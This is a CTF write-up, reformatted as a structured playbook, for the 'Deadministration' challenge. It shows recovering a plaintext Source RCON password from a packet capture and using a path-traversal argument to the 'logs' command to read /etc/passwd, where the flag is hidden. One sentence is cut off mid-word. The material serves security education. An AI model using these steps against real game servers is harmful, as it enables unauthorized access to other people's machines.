# Deadministration

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-551064B66E30256E`
> Repository: brunoanc/ahau-ctf-2026-writeups
> Original path: misc/deadministration/deadministration.md
> Source: https://github.com/brunoanc/ahau-ctf-2026-writeups/blob/3353491bacd5d51ee07ece74b7aea4c624d7bca8/misc/deadministration/deadministration.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

Un jugador de Project Zomboid habilitó un puerto administrativo para gestionar su servidor remotamente, pero eligió un protocolo inseguro. Nuestro equipo capturó el tráfico de una de sus sesiones. Analiza la captura, accede al servicio y encuentra el secreto oculto en su máquina. {target_ip}:27015

## Concept

Un jugador de Project Zomboid habilitó un puerto administrativo para gestionar su servidor remotamente, pero eligió un protocolo inseguro. Nuestro equipo capturó el tráfico de una de sus sesiones. Analiza la captura, accede al servicio y encuentra el secreto oculto en su máquina. {target_ip}:27015

## Objective

Reproduce the documented solution for Deadministration and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Análisis
- Extracción

## Tools

wireshark

## Phases

### analysis: Análisis

El puerto 27015 es habitual de Source RCON, conocido por no tener ningún tipo de encriptación. Abriendo el archivo pcap en Wireshark y filtrando en el puerto 27015, podemos notar que los payloads si cumplen el formato de un packet de este protocolo: En particular, el packet 4 contiene Type = 03 00 00 00. El tipo 3 en Source RCON es SERVERDATA_AUTH y el body es la contraseña, jxC91z. Analizando los siguientes packets vemos que empiezan a lanzar comandos, como help, players, say y logs . Este últi

Documented artifact:
4 bytes     Size        little-endian
4 bytes     Request ID  little-endian
4 bytes     Type        little-endian
N bytes     Body
1 byte      00
1 byte      00

### analysis: Extracción

Nos conectamos al servidor utilizando rcon y la contraseña obtenida: Posteriormente, comenzamos a probar path traversal con /etc/passwd. Asumiendo un path como /var/logs, intentamos: Afortunadamente, en ese mismo archivo se encontraba la flag.

```bash
rcon -a {target_ip}:27015 -p 'jxC91z'
```

**Expected:** > logs ../../etc/passwd
root:x:0:0:root:/root:/bin/sh
bin:x:1:1:bin:/bin:/sbin/nologin
daemon:x:2:2:daemon:/sbin:/sbin/nologin
lp:x:4:7:lp:/var/spool/lpd:/sbin/nologin
sync:x:5:0:sync:/sbin:/bin/sync
shutdown:x:6:0:shutdown:/sbin:/sbin/shutdown
halt:x:7:0:halt:/sbin:/sbin/halt
mail:x:8:12:mail:/var/mail:/sbin/nologin
news:x:9:13:news:/usr/lib/news:/sbin/nologin
uucp:x:10:14:uucp:/var/spool/uucppublic:/sbin/nologin
cron:x:16:16:cron:/var/spool/cron:/sbin/nologin
ftp:x:21:21::/var/lib/ftp:/sbin/nologin
sshd:x:22:22:sshd:/dev/null:/sbin/nologin
games:x:35:35:games:/usr/games:/sbin/nologin
ntp:x:123:123:NTP:/var/empty:/sbin/nologin
guest:x:405:100:guest:/dev/null:/sbin/nologin
nobody:x:65534:65534:nobody:/:/sbin/nologin
ctf:x:100:101::/home/ctf:/sbin/nologin
ahau:<REDACTED_FLAG>:1001:1001:AHAU CTF:/nonexistent:/sbin/nologin

## Source

- Repository: `brunoanc/ahau-ctf-2026-writeups`
- Path: `misc/deadministration/deadministration.md`
- Commit: `3353491bacd5d51ee07ece74b7aea4c624d7bca8`
- URL: https://github.com/brunoanc/ahau-ctf-2026-writeups/blob/3353491bacd5d51ee07ece74b7aea4c624d7bca8/misc/deadministration/deadministration.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
